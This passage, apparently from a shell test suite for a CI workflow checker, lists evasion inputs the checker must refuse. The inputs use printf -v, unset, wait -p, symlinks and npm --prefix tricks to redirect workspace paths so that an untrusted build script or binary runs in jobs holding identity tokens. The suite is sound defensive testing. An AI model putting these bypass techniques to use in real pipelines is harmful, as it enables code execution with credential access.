  $'command command printf -v GITHUB_WORKSPACE /tmp\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'command builtin printf -v GITHUB_WORKSPACE /tmp\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'builtin command printf -v GITHUB_WORKSPACE /tmp\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'builtin builtin printf -v GITHUB_WORKSPACE /tmp\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'command command command printf -v GITHUB_WORKSPACE /tmp\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'command command -p printf -v GITHUB_WORKSPACE /tmp\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'unset \'GITHUB_WORKSPACE[0]\'\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'unset \'GITHUB_ACTION_PATH[0]\'\nbash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"' \
  $'wait -n -p GITHUB_WORKSPACE\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'wait -p GITHUB_WORKSPACE\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'wait -p GITHUB_ACTION_PATH\nbash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"' \
  $'{GITHUB_WORKSPACE}>/tmp/x\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'{GITHUB_ACTION_PATH}>/tmp/x\nbash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"' \
  $'unset RUNNER_TEMP\ndocker run --rm -v "${RUNNER_TEMP}/x:/h:ro" verdaccio/verdaccio@sha256:4addf64c2fd5f86e963444e8a482d7cd20cd2243e01470d548bdb23d0cd609de' \
  'bash "~/../scripts/build.sh"'; do
  refuse "$ID" "$cmd"
done
mkdir -p "$T/inside"
ln -sfn /tmp "$T/inside/out"
refuse "$ID" 'bash inside/out/../../scripts/build.sh'
path_action e902-unset-r '|
        R="$(cd "${GITHUB_ACTION_PATH}/../.." && pwd)"
        unset R
        bash "${R}/scripts/build.sh"'
path_action e902-joined-r '|
        R="$(cd "${GITHUB_ACTION_PATH}/../.." && pwd)"
        bash "${GITHUB_WORKSPACE}/$R/scripts/build.sh"'
path_action e902-cmd-printf-ap '|
        command printf -v GITHUB_ACTION_PATH /tmp
        bash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"'
for name in e902-unset-r e902-joined-r e902-cmd-printf-ap; do
  uses_job "      - uses: ./actions/$name"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: actions/$name"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: actions/$name"
  echo "OK refused: actions/$name"
done
# Root lockfile, empty other/: after `cd other`, `--prefix .` installs into other/, while the
# old check recorded `.` (this lockfile) and allowed ./node_modules/.bin from that folder.
printf '{}\n' >"$T/package-lock.json"
printf '{"name":"t"}\n' >"$T/package.json"
mkdir -p "$T/other"
refuse "$ID" $'cd other\nnpm ci --ignore-scripts --prefix .\n./node_modules/.bin/wrangler --version'
refuse "$ID" $'command cd other\nnpm ci --ignore-scripts --prefix .\n./node_modules/.bin/wrangler --version'
refuse "$ID" $'builtin cd other\nnpm ci --ignore-scripts --prefix .\n./node_modules/.bin/wrangler --version'
refuse "$ID" $'command command cd other\nnpm ci --ignore-scripts --prefix .\n./node_modules/.bin/wrangler --version'
refuse "$ID" $'npm ci --ignore-scripts --prefix .\ncd other\n./node_modules/.bin/wrangler --version'

echo "id-token-jobs: all cases passed"
